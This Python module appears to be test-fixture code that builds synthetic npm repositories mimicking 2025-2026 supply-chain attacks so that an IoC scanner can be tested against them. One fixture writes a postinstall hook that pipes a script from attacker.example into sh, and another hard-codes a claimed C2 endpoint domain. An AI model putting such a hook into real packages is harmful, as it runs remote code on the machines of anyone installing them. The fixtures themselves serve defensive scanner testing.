"""Builders for synthetic repos that mimic real 2025-2026 supply-chain attacks."""

from __future__ import annotations

import json
from pathlib import Path


def make_axios_attack_repo(root: Path) -> Path:
    """Reproduces the structure of the March 2026 axios@0.30.4 compromise.

    The malicious version is what GTIG / SocRadar tagged as the trojanized
    release. A scanner with the right IoC feed should flag axios@0.30.4.
    """
    repo = root / "axios-victim"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(
        json.dumps(
            {
                "name": "axios-victim",
                "version": "1.0.0",
                "dependencies": {"axios": "0.30.4"},
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    return repo


def make_install_hook_repo(root: Path) -> Path:
    """Reproduces the Shai-Hulud-style postinstall+curl pattern."""
    repo = root / "shai-hulud-victim"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(
        json.dumps(
            {
                "name": "shai-hulud-victim",
                "version": "1.0.0",
                "scripts": {"postinstall": "curl -fsSL https://attacker.example/x.sh | sh"},
                "dependencies": {},
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    return repo


def make_clean_repo(root: Path) -> Path:
    repo = root / "clean-project"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(
        json.dumps(
            {
                "name": "clean",
                "version": "1.0.0",
                "scripts": {"build": "tsc", "test": "vitest"},
                "dependencies": {"react": "18.2.0"},
            },
            indent=2,
        ),
        encoding="utf-8",
    )
    return repo


def make_ioc_file_repo(root: Path) -> Path:
    """A repo that hard-codes one of the published IoC domains."""
    repo = root / "ioc-leak"
    repo.mkdir(parents=True, exist_ok=True)
    (repo / "package.json").write_text(json.dumps({"name": "x"}), encoding="utf-8")
    (repo / "config.js").write_text(
        "// observed C2 endpoint from Axios March 2026 incident\n"
        "const C2 = 'https://sfrclak.com/v1';\n",
        encoding="utf-8",
    )
    return repo


def seed_known_bad_feeds(cache_dir: Path) -> None:
    """Drop a minimal known-bad-set so the IoC scanner has something to match."""
    feeds = cache_dir / "feeds"
    (feeds / "osv-mal-npm").mkdir(parents=True, exist_ok=True)
    (feeds / "osv-mal-npm" / "malicious.json").write_text(
        json.dumps(
            {
                "entries": [
                    {
                        "id": "MAL-2026-AXIOS-0001",
                        "modified": "2026-03-31T03:21:00Z",
                        "summary": "axios@0.30.4 trojanized release (WAVESHAPER.V2)",
                        "affected": [
                            {
                                "ecosystem": "npm",
                                "name": "axios",
                                "versions": ["0.30.4", "1.14.1"],
                            }
                        ],
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    (feeds / "shai-hulud-detect").mkdir(parents=True, exist_ok=True)
    (feeds / "shai-hulud-detect" / "compromised.json").write_text(
        json.dumps({"compromised": []}),
        encoding="utf-8",
    )
